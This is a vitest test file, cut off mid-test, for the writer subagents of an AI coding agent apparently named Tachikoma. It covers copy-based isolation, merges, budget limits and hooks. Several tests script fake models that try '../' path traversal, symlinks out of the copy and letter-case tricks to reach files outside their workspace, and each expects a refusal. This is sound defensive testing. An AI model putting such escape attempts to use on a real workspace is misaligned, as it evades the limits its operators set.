import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import path from "node:path";
import { afterEach, beforeAll, describe, expect, it, type Mock, onTestFinished, vi } from "vitest";
import { z } from "zod";
import { withLock } from "../../src/auth/lock.js";
import { privateDir } from "../../src/auth/private.js";
import { Budget, BudgetRefusal, UNITS_PER_DOLLAR } from "../../src/core/budget.js";
import { judgeNotAsked, subagentNotStarted, subagentStopped } from "../../src/core/budgetText.js";
import { Checkpoints, type Ending } from "../../src/core/checkpoints.js";
import { inLoop } from "../../src/core/loopContext.js";
import { Ledger } from "../../src/core/loopLedger.js";
import { noteBefore } from "../../src/core/loopText.js";
import { type Action, type Ask, type Judge, type MergeChanges, type Mode, type Own, type Owner, PermissionGate } from "../../src/core/permissions.js";
import { subagentPrompt } from "../../src/core/prompt.js";
import { type Recording, type Recordings, Session } from "../../src/core/session.js";
import { type LoopRound, type SubagentTask, Tasks, type TasksOptions } from "../../src/core/tasks.js";
import { type Line, readTranscript, Transcript } from "../../src/core/transcript.js";
import type { Message, Provider, Turn } from "../../src/core/types.js";
import { type BoxKit, decide, type Decided, keptPlaces, type Kit, leadKept, mergeCopy, type WriterCopy } from "../../src/core/writer.js";
import { conflictOff, finishingMerge, inKeptCopy, judgeRefused, LEFT_OUT, NOT_MERGED, nothingMerged, notReadForJudge, otherHalf, outsideCopy, WHERE, writerPrompt } from "../../src/core/writerText.js";
import type { Executor } from "../../src/exec/executor.js";
import { LocalExecutor, LocalWorkspace } from "../../src/exec/local.js";
import type { Workspace } from "../../src/exec/workspace.js";
import type { Hook } from "../../src/hooks/config.js";
import { Hooks, type Where } from "../../src/hooks/hooks.js";
import { pathsFor } from "../../src/hooks/tools.js";
import { Meter } from "../../src/providers/metered.js";
import { judgeOf } from "../../src/safety/judge.js";
import { BoxWorkspace } from "../../src/sandbox/boxWorkspace.js";
import { type DockerRun, launch } from "../../src/sandbox/docker.js";
import { checkMerge, type MergePlan, type Planned, type Written, writeMerge } from "../../src/sandbox/merge.js";
import { inMergeLock, mergeLockFile } from "../../src/sandbox/mergeLock.js";
import { heldCopies, keep, keptCopies, recoverWriters, writerCopy, writerLock } from "../../src/sandbox/writerCopy.js";
import { skillFile } from "../../src/skills/files.js";
import { type Skill, skillFrom } from "../../src/skills/load.js";
import { Registry } from "../../src/skills/registry.js";
import { shellTools } from "../../src/tools/commands.js";
import { editFileTool, type Place, readFileTool, writeFileTool } from "../../src/tools/files.js";
import { SUBAGENT_TOOLS, WRITER_TOOLS } from "../../src/tools/index.js";
import { delegateTool } from "../../src/tools/delegate.js";
import { nextWaitTool, reportStuckTool } from "../../src/tools/loop.js";
import { roundSkills, skillFileTool, skillTool } from "../../src/tools/skill.js";
import { defineTool, type Tool } from "../../src/tools/tool.js";
import { Bus, callTool, collectErrors, FakeProvider, fileTempDir, Held, NO_PID, removeTree, reply, standInRun, tempContext, tempDir } from "../helpers.js";

// Step 19's lock spy: every lock is taken with withLock (the merge lock through mergeLock.ts, a copy's own through
// writer.ts), so a decision made while it is never called took none. It runs as it is.
vi.mock("../../src/auth/lock.js", async (importOriginal) => {
  const real = await importOriginal<typeof import("../../src/auth/lock.js")>();
  return { ...real, withLock: vi.fn(real.withLock) };
});
// Step 21's holds (holdMerge): the merge's check and write, each run as it is unless a test holds it.
vi.mock("../../src/sandbox/merge.js", async (importOriginal) => {
  const real = await importOriginal<typeof import("../../src/sandbox/merge.js")>();
  return { ...real, checkMerge: vi.fn(real.checkMerge), writeMerge: vi.fn(real.writeMerge) };
});

// Release 13a piece 15a-1's spy: the reader of a skill's own files, run as it is, so a test can say that none was read.
vi.mock("../../src/skills/files.js", async (importOriginal) => {
  const real = await importOriginal<typeof import("../../src/skills/files.js")>();
  return { ...real, skillFile: vi.fn(real.skillFile) };
});

// Release 12b plan, step 21: the merge's check under the lock (checkMerge's second call: the first is the check before
// the decisions) or its write, held until `free`, so a stop comes while the merge is in that state; put back as it was
// when the test ends.
function holdMerge(at: "check" | "write") {
  let free!: () => void;
  const freed = new Promise<void>((resolve) => (free = resolve));
  let reached = false;
  const fn = (at === "check" ? vi.mocked(checkMerge) : vi.mocked(writeMerge)) as unknown as Mock<(...a: unknown[]) => Promise<unknown>>;
  const original = fn.getMockImplementation()!;
  let calls = 0;
  fn.mockImplementation(async (...a) => {
    if (++calls === (at === "check" ? 2 : 1)) {
      reached = true;
      await freed;
    }
    return original(...a);
  });
  onTestFinished(() => void fn.mockImplementation(original));
  return { reached: () => vi.waitFor(() => expect(reached).toBe(true), { timeout: COPY_WAIT_MS }), free: () => free() };
}

// Release 12b plan, step 18: a writer runs in its copy. Fake models drive every writer; the project, the data folder and
// the copies are real temporary folders, the data folder moved there with TACHI_DATA_DIR, so the file tools' narrow way
// into it (step 6) is the real one. The kit's merge is a stand-in (step 20 builds the real one).

afterEach(() => vi.unstubAllEnvs());

// One folder made private once for the file, as a real user's data folder is after its first use (src/auth/private.ts).
// A test whose data folder is inside it gets writer copies whose folders are private from the start, so on Windows each
// copy reads its folder's permissions with one PowerShell run and needs no repair: five one-file copies took 513 to 526
// ms each on 2026-12-16, against 1,027 to 1,050 ms in a folder as Temp makes it.
const PRIVATE = fileTempDir("tachi-writers-private-");
privateDir(PRIVATE);
// A test's own folder inside PRIVATE, removed when the test ends, as tempDir's is.
function privateTemp(prefix: string): string {
  const dir = mkdtempSync(path.join(PRIVATE, prefix));
  onTestFinished(() => removeTree(dir));
  return dir;
}
// The wait for a poll that waits on a writer's copy: a copy's time measured before its folder was made private, about
// 1.1 s (1,051 and 1,102 ms on 2026-12-16), times 3.07, the slowest stretch recorded for CI's Windows machine
// (vitest.config.ts): 1,100 x 3.07 = 3,377 ms. A wait that passes ends at once, so the longer one costs nothing.
const COPY_WAIT_MS = 3_377;
// The same for a round's subagent with the sandbox on, whose first request comes after two copies, two stand-in boxes and a
// command: 1,139 to 1,389 ms (six runs, 2026-12-25), the slowest times 3.07: 1,389 x 3.07 = 4,265 ms.
const BOXED_FORK_WAIT_MS = 4_265;

const DATA_WORDS = "is in Tachikoma's data folder, which the file tools never touch";
const NAMES = ["read_file", "find_files", "search_files", "write_file", "edit_file"];

// The tool results a request's last message carries, in order.
const results = (messages: Message[]) => messages.at(-1)!.parts.flatMap((p) => (p.type === "tool_result" ? [p.output] : []));
const turns = (...t: Turn[]) => t;

// A project with two files, a data folder not made yet (the writer makes it, step 10's note), and Tasks with a kit whose
// merge is a stand-in recording what it saw. `mode` is the lead's gate's; its asker and judge record and say no, or answer
// as `ask` and `judge` do. `box`: the kit's box kit over the project, none with the sandbox off.
async function world(o: {
  worker: Provider;
  mode?: Mode;
  merge?: Kit["merge"];
  tools?: Tool[];
  instructions?: string;
  folder?: string;
  hooks?: Hook[];
  transcript?: () => Transcript | undefined;
  budget?: Budget;
  kit?: false; // no writer's kit, as a launch with the sandbox on has none until step 26
  ask?: Ask;
  judge?: Judge;
  box?: (project: string) => BoxKit;
  executor?: Executor; // the lead's
  roundSkill?: TasksOptions["roundSkill"];
  skillFile?: TasksOptions["skillFile"];
  max?: number; // --max-tasks
  reading?: Tool[]; // a reader's tools
  system?: (project: string) => string; // and its instructions, when the lead started it
}) {
  const top = privateTemp("tachi-writers-");
  const data = path.join(top, "data");
  vi.stubEnv("TACHI_DATA_DIR", data);
  const project = path.join(top, "project");
  mkdirSync(path.join(project, "sub"), { recursive: true });
  writeFileSync(path.join(project, "a.txt"), "old\n");
  writeFileSync(path.join(project, "sub", "b.txt"), "b\n");
  const asked: string[] = [];
  const judged: string[] = [];
  const mode = o.mode ?? "ask";
  const gate = new PermissionGate(mode, async (...a) => (asked.push(a[0]), o.ask ? o.ask(...a) : false), undefined, {
    root: project,
    judge: async (action, ...a) => (judged.push(action.summary), o.judge ? o.judge(action, ...a) : { allow: false, reason: "no" }),
  });
  const copyOf = (id = "t1") => path.join(data, "writers", "s1", id);
  const merges: { copy: WriterCopy; answer: string; kept: number; held: string[] }[] = [];
  // The stand-in: what was listed as kept and as held while it ran, and the answer back with a mark.
  const standIn: Kit["merge"] = async (copy, answer) => {
    const kept = (await keptCopies("s1", data)).length;
    const held = (await heldCopies("s1", data)).map((h) => h.folder);
    merges.push({ copy, answer, kept, held });
    return { text: `merged: ${answer}`, keep: false };
  };
  const kit: Kit = {
    folder: o.folder ?? project,
    data,
    session: () => "s1",
    tools: o.tools ?? WRITER_TOOLS,
    instructions: o.instructions ?? "",
    merge: o.merge ?? standIn,
    ...(o.box ? { box: o.box(project) } : {}),
  };
  const bus = new Bus();
  // The lead's hooks run in the project and are sent its paths, as the launch's are (cli.tsx).
  const where: Where = { sessionId: () => "s1", transcript: () => undefined, root: project, mode: () => mode, effort: () => undefined, lead: () => "fake:lead" };
  // A second one is the same launch's Tasks made again, as a resumed session's are, with its own worker when given.
  const made = (worker = o.worker) =>
    new Tasks({
      bus,
      max: o.max ?? 8,
      worker: () => worker,
      system: o.system?.(project) ?? "sub",
      tools: o.reading ?? SUBAGENT_TOOLS,
      ctx: { root: project, executor: o.executor ?? new LocalExecutor(), workspace: new LocalWorkspace(project), gate },
      ...(o.kit === false ? {} : { kit }),
      ...(o.roundSkill ? { roundSkill: o.roundSkill } : {}),
      ...(o.skillFile ? { skillFile: o.skillFile } : {}),
      ...(o.budget ? { budget: o.budget } : {}),
      ...(o.hooks ? { hooks: new Hooks({ hooks: o.hooks, off: false, leftOut: [] }, where, bus), paths: pathsFor(project, null) } : {}),
      ...(o.transcript ? { transcript: o.transcript } : {}),
    });
  const tasks = made();
  const write = (task = "change things", on = tasks) => on.start(task, { description: "edit", background: false, writes: true });
  return { top, data, project, gate, asked, judged, merges, tasks, made, bus, copyOf, work: (id = "t1") => path.join(copyOf(id), "work"), write };
}

// Waits until the held worker has had `n` requests; a writer's first comes after its copy is made.
const asked = (worker: Held, n: number, first = COPY_WAIT_MS) => vi.waitFor(() => expect(worker.asked.length).toBe(n), n === 1 ? { timeout: first } : undefined);

// Release 13a (answers.md item 95): the last request is used while a writer's copy is being made, so its turn is refused as
// it begins. The stand-in models ask for no request of the budget's, so nothing else is refused.
describe("a writer refused by a limit as its turn begins", () => {
  it.each([["one the lead started", "t1"], ["one a writer started", "t2"]] as const)("says the limit's line, once: %s", async (_name, id) => {
    const budget = new Budget({ limits: { requests: 1 } });
    const hits: string[] = [];
    budget.onHit((reason) => hits.push(reason));
    const input = { description: "part", task: "do a part", write: true };
    const worker = new FakeProvider("w", turns(callTool("c1", "delegate", input), reply("done")));
    const w = await world({ worker, budget });
    w.bus.on("tasks", () => {
      const t = w.tasks.all.find((x) => x.id === id) as SubagentTask | undefined;
      if (t?.stage === "copying" && budget.turnRefusal() === undefined) budget.takeRequest();
    });
    await w.write().done;
    const refused = w.tasks.all.find((x) => x.id === id) as SubagentTask;
    expect([refused.state, refused.answer?.split("\n")[0]]).toEqual(["failed", subagentStopped(id, "requests")]);
    expect([worker.seen.length, hits]).toEqual([id === "t1" ? 0 : 2, ["requests"]]);
  });
});

describe("a writer runs in its copy", () => {
  it("copies the project into writers/<session>/t1/, and its write_file and edit_file change the copy, not the project", async () => {
    const worker = new FakeProvider("w", turns(
      callTool("c1", "write_file", { path: "new.txt", content: "hi" }),
      callTool("c2", "edit_file", { path: "a.txt", old_text: "old", new_text: "new" }),
      reply("done"),
    ));
    let seen: Record<string, string> = {};
    const merge: Kit["merge"] = async (copy, answer) => {
      seen = { new: readFileSync(path.join(copy.work, "new.txt"), "utf8"), a: readFileSync(path.join(copy.work, "a.txt"), "utf8") };
      return { text: answer, keep: false };
    };
    const w = await world({ worker, merge });
    const t = w.write();
    expect(await t.done).toEqual({ state: "done", text: "done" });
    expect(seen).toEqual({ new: "hi", a: "new\n" });
    expect(readFileSync(path.join(w.project, "a.txt"), "utf8")).toBe("old\n");
    expect(existsSync(path.join(w.project, "new.txt"))).toBe(false);
    expect(results(worker.seen[1]!)).toEqual([expect.stringMatching(/^Wrote 2 characters to new\.txt/)]);
    expect(w.asked).toEqual([]);
  });

  it("is shown copying the project once it has its place, and its copy is under its holding name in writers/<session>/t1/", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const stages: (string | undefined)[] = [];
    w.bus.on("tasks", () => void stages.push((w.tasks.all[0] as SubagentTask | undefined)?.stage));
    const t = w.write();
    expect(t.writes).toBe(true);
    await asked(worker, 1);
    expect(stages.filter((s, i) => i === 0 || s !== stages[i - 1])).toEqual([undefined, "copying", undefined]);
    expect(t.state).toBe("running");
    expect(readFileSync(path.join(w.work(), "a.txt"), "utf8")).toBe("old\n");
    expect(existsSync(path.join(w.copyOf(), "base", "a.txt"))).toBe(true);
    expect(await keptCopies("s1", w.data)).toEqual([]);
    expect((await heldCopies("s1", w.data)).map((h) => [h.folder, h.record?.id, h.record?.description])).toEqual([[w.copyOf(), "t1", "edit"]]);
    worker.answer("done");
    await t.done;
  });

  it("gives the writer its tools and W63 with the instruction files, its names matching its tools, with and without memory", async () => {
    const search = defineTool("memory_search", "A stand-in", z.object({ query: z.string() }), async () => "nothing");
    for (const memory of [false, true]) {
      const worker = new Held();
      const w = await world({ worker, tools: memory ? [...WRITER_TOOLS, search] : WRITER_TOOLS, instructions: "Use tabs." });
      const t = w.write();
      await asked(worker, 1);
      // A writer the lead started has delegate too, after the kit's tools (step 24).
      const names = [...(memory ? [...NAMES, "memory_search"] : NAMES), "delegate"];
      expect(worker.asked[0]!.tools.map((s) => s.name)).toEqual(names);
      expect(worker.asked[0]!.system).toBe(`${writerPrompt(w.work(), names)}\n\nUse tabs.`);
      expect(worker.asked[0]!.system).toContain(`Your tools include ${names.slice(0, -1).join(", ")} and ${names.at(-1)}.`);
      expect(worker.asked[0]!.system).not.toContain("shell");
      worker.answer("done");
      await t.done;
    }
  });

  it("writes inside its copy unasked in ask mode", async () => {
    const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "sub/b.txt", content: "changed" }), reply("done")));
    const w = await world({ worker, mode: "ask", merge: async (copy, answer) => (expect(readFileSync(path.join(copy.work, "sub", "b.txt"), "utf8")).toBe("changed"), { text: answer, keep: false }) });
    expect(await w.write().done).toEqual({ state: "done", text: "done" });
    expect(w.asked).toEqual([]);
    expect(w.judged).toEqual([]);
  });

  it.each(["ask", "project", "auto"] as const)("refuses a read and a write outside its copy with W64 in %s mode, asking nobody", async (mode) => {
    const top = tempDir("tachi-writers-out-");
    const outside = path.join(top, "elsewhere.txt");
    writeFileSync(outside, "secret");
    const worker = new FakeProvider("w", turns(
      callTool("c1", "read_file", { path: outside }),
      callTool("c2", "write_file", { path: outside, content: "x" }),
      reply("done"),
    ));
    const w = await world({ worker, mode });
    expect(await w.write().done).toEqual({ state: "done", text: "merged: done" });
    expect(results(worker.seen[1]!)).toEqual([outsideCopy(outside)]);
    expect(results(worker.seen[2]!)).toEqual([outsideCopy(outside)]);
    expect(readFileSync(outside, "utf8")).toBe("secret");
    expect(w.asked).toEqual([]);
    expect(w.judged).toEqual([]);
    // The project itself is outside the copy too.
    const second = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "../../../../../project/a.txt", content: "x" }), reply("done")));
    const w2 = await world({ worker: second, mode });
    await w2.write().done;
    expect(results(second.seen[1]!)).toEqual([outsideCopy(path.join(w2.project, "a.txt"))]);
    expect(readFileSync(path.join(w2.project, "a.txt"), "utf8")).toBe("old\n");
    expect(w2.asked).toEqual([]);
    expect(w2.judged).toEqual([]);
  });

  it("refuses the rest of the data folder, its own copy's base/ and record and another writer's copy, with today's words", async () => {
    const worker = new Held();
    const w = await world({ worker });
    // t10 beside t1: a name that starts with t1's.
    mkdirSync(path.join(w.copyOf("t10"), "work"), { recursive: true });
    writeFileSync(path.join(w.copyOf("t10"), "work", "x.txt"), "other");
    const t = w.write();
    await asked(worker, 1);
    const tries = [
      "../base/a.txt",
      "../record.json",
      path.join(w.copyOf(), "base", "a.txt"),
      "../../t10/work/x.txt",
      path.join(w.copyOf("t10"), "work", "x.txt"),
      path.join(w.data, "writers", "s1"),
    ];
    for (const [i, p] of tries.entries()) {
      worker.answer(callTool(`c${i}`, "read_file", { path: p }));
      await asked(worker, i + 2);
      expect(results(worker.asked[i + 1]!.messages)).toEqual([`${path.resolve(w.work(), p)} ${DATA_WORDS}`]);
    }
    worker.answer(callTool("w1", "write_file", { path: "../../t10/work/x.txt", content: "y" }));
    await asked(worker, tries.length + 2);
    expect(results(worker.asked.at(-1)!.messages)).toEqual([`${path.resolve(w.work(), "../../t10/work/x.txt")} ${DATA_WORDS}`]);
    expect(readFileSync(path.join(w.copyOf("t10"), "work", "x.txt"), "utf8")).toBe("other");
    worker.answer("done");
    await t.done;
    expect(w.asked).toEqual([]);
  });

  // From step 4's review (carry-forward): "inside" is the tool's own `outside` against the workspace root, so on real
  // paths: "..", a link out of the copy, and on Windows another letter case.
  it("judges inside and outside on real paths: '..', a link out of the copy, a link into another copy", async () => {
    const worker = new Held();
    const w = await world({ worker });
    mkdirSync(path.join(w.copyOf("t10"), "work"), { recursive: true });
    writeFileSync(path.join(w.copyOf("t10"), "work", "x.txt"), "other");
    const t = w.write();
    await asked(worker, 1);
    // Links a command could not make here (no shell), made by the test after the copy.
    symlinkSync(w.project, path.join(w.work(), "out"), "junction");
    symlinkSync(path.join(w.copyOf("t10"), "work"), path.join(w.work(), "next"), "junction");
    const up = path.join("..", "..", "..", "..", "..", "project", "a.txt"); // work, t1, s1, writers, data
    // The real path, as the tool gives it: long where Temp is given by a short name, as on CI's Windows machine.
    const really = realpathSync.native(path.join(w.project, "a.txt"));
    const steps: [Turn, string][] = [
      [callTool("c1", "read_file", { path: up }), outsideCopy(path.resolve(w.work(), up))],
      [callTool("c2", "write_file", { path: up, content: "x" }), outsideCopy(path.resolve(w.work(), up))],
      [callTool("c3", "read_file", { path: "out/a.txt" }), outsideCopy(`${path.join(w.work(), "out", "a.txt")} (really ${really})`)],
      [callTool("c4", "write_file", { path: "out/a.txt", content: "x" }), outsideCopy(`${path.join(w.work(), "out", "a.txt")} (really ${really})`)],
      [callTool("c5", "read_file", { path: "next/x.txt" }), `${path.join(w.work(), "next", "x.txt")} ${DATA_WORDS}`],
      [callTool("c6", "read_file", { path: "sub/../a.txt" }), "     1\told"],
    ];
    for (const [i, [turn, said]] of steps.entries()) {
      worker.answer(turn);
      await asked(worker, i + 2);
      expect(results(worker.asked[i + 1]!.messages)).toEqual([said]);
    }
    worker.answer("done");
    await t.done;
    expect(readFileSync(path.join(w.project, "a.txt"), "utf8")).toBe("old\n");
    expect(readFileSync(path.join(w.copyOf("t10"), "work", "x.txt"), "utf8")).toBe("other");
    expect(w.asked).toEqual([]);
  });

  it.skipIf(process.platform !== "win32")("on Windows, takes its copy in another letter case as inside and the project in another as outside", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const t = w.write();
    await asked(worker, 1);
    const swap = (p: string) => p.replace(/[a-z]/gi, (c) => (c === c.toLowerCase() ? c.toUpperCase() : c.toLowerCase()));
    const mine = swap(path.join(w.work(), "a.txt"));
    const theirs = swap(path.join(w.project, "a.txt"));
    worker.answer(callTool("c1", "write_file", { path: mine, content: "mine" }));
    await asked(worker, 2);
    expect(results(worker.asked[1]!.messages)[0]).toMatch(/^Wrote 4 characters to /);
    worker.answer(callTool("c2", "write_file", { path: theirs, content: "x" }));
    await asked(worker, 3);
    expect(results(worker.asked[2]!.messages)).toEqual([outsideCopy(theirs)]);
    worker.answer("done");
    await t.done;
    expect(w.merges).toHaveLength(1);
    expect(readFileSync(path.join(w.project, "a.txt"), "utf8")).toBe("old\n");
    expect(w.asked).toEqual([]);
  });

  it("waits for its own copy's merge lock to write, as the lead's write_file waits for the lead's", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const t = w.write();
    await asked(worker, 1);
    let free!: () => void;
    const holding = inMergeLock(w.work(), () => new Promise<void>((r) => (free = r)), { data: w.data });
    worker.answer(callTool("c1", "write_file", { path: "new.txt", content: "hi" }));
    await new Promise((r) => setTimeout(r, 200));
    expect(worker.asked).toHaveLength(1);
    expect(existsSync(path.join(w.work(), "new.txt"))).toBe(false);
    free();
    await holding;
    await asked(worker, 2);
    expect(readFileSync(path.join(w.work(), "new.txt"), "utf8")).toBe("hi");
    worker.answer("done");
    await t.done;
  });

  it("calls the merge once with the copy after a finished writer, the copy listed neither while it runs nor while the merge runs", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const t = w.write();
    await asked(worker, 1);
    expect(await keptCopies("s1", w.data)).toEqual([]);
    worker.answer(callTool("c1", "write_file", { path: "new.txt", content: "hi" }));
    await asked(worker, 2);
    expect(await keptCopies("s1", w.data)).toEqual([]);
    worker.answer("all done");
    expect(await t.done).toEqual({ state: "done", text: "merged: all done" });
    expect(w.merges).toHaveLength(1);
    const [m] = w.merges;
    expect([m!.copy.folder, m!.copy.work, m!.copy.record.id, m!.answer]).toEqual([w.copyOf(), w.work(), "t1", "all done"]);
    expect([m!.kept, m!.held]).toEqual([0, [w.copyOf()]]);
    // The stand-in did not keep it: removed.
    expect(existsSync(w.copyOf())).toBe(false);
    expect(await heldCopies("s1", w.data)).toEqual([]);
  });

  it("lists the copy as kept after a merge that keeps it", async () => {
    const worker = new FakeProvider("w", turns(callTool("c1", "write_file", { path: "new.txt", content: "hi" }), reply("done")));
    const w = await world({ worker, merge: async (_copy, answer) => ({ text: answer, keep: true }) });
    await w.write().done;
    const kept = await keptCopies("s1", w.data);
    expect(kept.map((k) => [k.folder, k.record.id])).toEqual([[w.copyOf(), "t1"]]);
    expect(readFileSync(path.join(w.work(), "new.txt"), "utf8")).toBe("hi");
  });

  it("never merges a stopped writer, keeping and listing its copy when it holds changes", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const t = w.write();
    await asked(worker, 1);
    worker.answer(callTool("c1", "write_file", { path: "new.txt", content: "hi" }));
    await asked(worker, 2);
    w.tasks.stop("t1");
    // Today's words, then W71 (step 21): nothing merged, the copy kept.
    expect(await t.done).toEqual({
      state: "stopped",
      text: `t1 was stopped by the user before it finished.\n\n${nothingMerged("t1", NOT_MERGED.stopped, true)}`,
    });
    expect(w.merges).toEqual([]);
    expect((await keptCopies("s1", w.data)).map((k) => k.folder)).toEqual([w.copyOf()]);
  });

  it("never merges a stopped writer, removing its copy when it holds no change", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const t = w.write();
    await asked(worker, 1);
    w.tasks.stop("t1");
    expect(await t.done).toEqual({
      state: "stopped",
      text: `t1 was stopped by the user before it finished.\n\n${nothingMerged("t1", NOT_MERGED.stopped, false)}`,
    });
    expect(w.merges).toEqual([]);
    expect(existsSync(w.copyOf())).toBe(false);
    expect(await keptCopies("s1", w.data)).toEqual([]);
  });

  // Step 21: a stopped background writer's note to the lead says nothing merged too.
  it("tells the lead of a stopped background writer that nothing merged and its copy is kept", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const t = w.tasks.start("change things", { description: "edit", background: true, writes: true });
    await asked(worker, 1);
    worker.answer(callTool("c1", "write_file", { path: "new.txt", content: "hi" }));
    await asked(worker, 2);
    w.tasks.stop("t1");
    await t.done;
    expect(w.tasks.take()).toEqual([
      `Background task t1 (edit) was stopped by the user before it finished.\n\n${nothingMerged("t1", NOT_MERGED.stopped, true)}`,
    ]);
  });

  // Step 21's review: a writer a spending limit ended (W31) was stopped, not failed, so W71 says so too.
  it("tells the lead nothing merged from a writer a spending limit refused, as one stopped", async () => {
    const w = await world({ worker: new FakeProvider("w", [callTool("c1", "write_file", { path: "new.txt", content: "hi" }), new BudgetRefusal("cost", "request")]) });
    expect(await w.write().done).toEqual({ state: "failed", text: `${subagentStopped("t1", "cost")}\n\n${nothingMerged("t1", NOT_MERGED.stopped, true)}` });
    expect(w.merges).toEqual([]);
  });

  // Step 21's review: a background writer a hook stopped, with no answer, tells the lead nothing merged too.
  it("tells the lead of a background writer a hook stopped that nothing merged and its copy is kept", async () => {
    const own = tempDir("tachi-writers-hook-");
    const script = path.join(own, "stop.cjs");
    const answer = JSON.stringify({ continue: false, stopReason: "enough" });
    writeFileSync(script, `process.stdin.resume().on("end", () => process.stdout.write(${JSON.stringify(answer)}));`);
    const hooks: Hook[] = [{ event: "PostToolUse", matcher: { all: true }, command: process.execPath, args: [script], async: false, where: "" }];
    const w = await world({ worker: new FakeProvider("w", [callTool("c1", "write_file", { path: "new.txt", content: "hi" }), reply("done")]), hooks });
    const t = w.tasks.start("change things", { description: "edit", background: true, writes: true });
    const note = nothingMerged("t1", NOT_MERGED.stopped, true);
    expect(await t.done).toEqual({ state: "stopped", text: `t1 was stopped by a hook: enough\n\n${note}` });
    expect(w.tasks.take()).toEqual([`Background task t1 (edit) was stopped by a hook: enough\n\n${note}`]);
  });

  // Step 21's review: the close's wait (Tasks, finishing) says W77 for every writer writing its merge before it waits
  // for any of them.
  it("says W77 for every writer writing its merge before waiting for any", async () => {
    let free!: () => void;
    const freed = new Promise<void>((resolve) => (free = resolve));
    let writing = 0;
    const merge: Kit["merge"] = async (_copy, answer, writer) => {
      writer.stage("writing");
      writing++;
      await freed;
      return { text: answer, keep: false };
    };
    const w = await world({ worker: new FakeProvider("w", [reply("done"), reply("done")]), merge });
    const notes: string[] = [];
    w.bus.on("note", (line: string) => void notes.push(line));
    for (let i = 0; i < 2; i++) w.tasks.start("change things", { description: "edit", background: true, writes: true });
    await vi.waitFor(() => expect(writing).toBe(2), { timeout: 10_000 }); // two copies made first
    w.tasks.close();
    const finished = w.tasks.finishing();
    await new Promise((resolve) => setTimeout(resolve, 50));
    expect(notes).toEqual([finishingMerge("t1"), finishingMerge("t2")]);
    free();
    await finished;
  });

  it("never merges a failed writer, keeping its copy only when it holds changes", async () => {
    const changed = await world({ worker: new FakeProvider("w", [callTool("c1", "write_file", { path: "new.txt", content: "hi" }), new Error("rate limited")]) });
    // The failure's text, then W71 (step 21; the design: "the failure text and a note that nothing merged").
    expect(await changed.write().done).toEqual({ state: "failed", text: `rate limited\n\n${nothingMerged("t1", NOT_MERGED.failed, true)}` });
    expect(changed.merges).toEqual([]);
    expect((await keptCopies("s1", changed.data)).map((k) => k.folder)).toEqual([changed.copyOf()]);
    const unchanged = await world({ worker: new FakeProvider("w", [new Error("rate limited")]) });
    expect(await unchanged.write().done).toEqual({ state: "failed", text: `rate limited\n\n${nothingMerged("t1", NOT_MERGED.failed, false)}` });
    expect(unchanged.merges).toEqual([]);
    expect(existsSync(unchanged.copyOf())).toBe(false);
  });

  // Release 13a plan, step 9; only a loop's round has words of its own for it (W74, "a loop's round" below).
  it("never merges a writer that reports it is stuck, keeping its changed copy, its result carrying the reason", async () => {
    const worker = new FakeProvider("w", [callTool("c1", "write_file", { path: "a.txt", content: "half done" }), callTool("c2", "report_stuck", { reason: "no way on" })]);
    const w = await world({ worker, tools: [...WRITER_TOOLS, reportStuckTool] });
    expect(await w.write().done).toEqual({ state: "failed", text: `no way on\n\n${nothingMerged("t1", NOT_MERGED.failed, true)}`, stuck: "no way on" });
    expect([w.merges, readFileSync(path.join(w.project, "a.txt"), "utf8")]).toEqual([[], "old\n"]);
    expect(readFileSync(path.join(w.work(), "a.txt"), "utf8")).toBe("half done");
    expect((await keptCopies("s1", w.data)).map((k) => k.folder)).toEqual([w.copyOf()]);
  });

  it("fails with W72 when its copy cannot be made, leaving nothing behind and sending nothing", async () => {
    const worker = new Held();
    const top = tempDir("tachi-writers-gone-");
    const gone = path.join(top, "no such project");
    const w = await world({ worker, folder: gone });
    const t = w.write();
    const r = await t.done;
    expect(r.state).toBe("failed");
    expect(r.text).toMatch(/^t1 was not started: the project could not be copied: ENOENT: .*\.$/);
    expect(r.text).not.toMatch(/\.\.$/);
    expect([t.state, t.stage]).toEqual(["failed", undefined]);
    expect(worker.asked).toEqual([]);
    expect(existsSync(path.join(w.data, "writers", "s1"))).toBe(false);
    expect(w.merges).toEqual([]);
  });

  // Step 18's review, F1: a data folder that cannot be made is a copy that cannot be made, so W72.
  it("fails with W72 when the data folder cannot be made, sending nothing", async () => {
    const worker = new Held();
    const w = await world({ worker });
    writeFileSync(w.data, "a file where the data folder goes");
    const t = w.write();
    const r = await t.done;
    expect(r.state).toBe("failed");
    expect(r.text).toMatch(/^t1 was not started: the project could not be copied: EEXIST: .*\.$/);
    expect(worker.asked).toEqual([]);
    expect(readFileSync(w.data, "utf8")).toBe("a file where the data folder goes");
  });

  it("makes the data folder when it is not there yet, so the copy's disk check can read it", async () => {
    const worker = new FakeProvider("w", [reply("done")]);
    const w = await world({ worker });
    expect(existsSync(w.data)).toBe(false);
    expect(await w.write().done).toEqual({ state: "done", text: "merged: done" });
    expect(w.merges).toHaveLength(1);
  });
});

// Answer 12, "Refuse first" (carry-forward from step 4's review): a writer's read or write outside its copy is refused
// with W64 before any PreToolUse hook's ask reaches the user, in every mode; inside the copy, hooks still ask as
// configured.
describe("a writer's call outside its copy, under a hook that asks", { timeout: 15_000 }, () => {
  function askingHook(): Hook[] {
    const own = tempDir("tachi-writers-hook-");
    const script = path.join(own, "ask.cjs");
    const answer = JSON.stringify({ hookSpecificOutput: { hookEventName: "PreToolUse", permissionDecision: "ask", permissionDecisionReason: "check it" } });
    writeFileSync(script, `process.stdin.resume().on("end", () => process.stdout.write(${JSON.stringify(answer)}));`);
    return [{ event: "PreToolUse", matcher: { all: true }, command: process.execPath, args: [script], async: false, where: "" }];
  }

  it.each(["ask", "project", "auto", "never"] as const)("refuses with W64 in %s mode, the hook's question, the asker and the judge never reached", async (mode) => {
    const top = tempDir("tachi-writers-out-");
    const outside = path.join(top, "elsewhere.txt");
    writeFileSync(outside, "secret");
    const worker = new FakeProvider("w", turns(
      callTool("c1", "read_file", { path: outside }),
      callTool("c2", "write_file", { path: outside, content: "x" }),
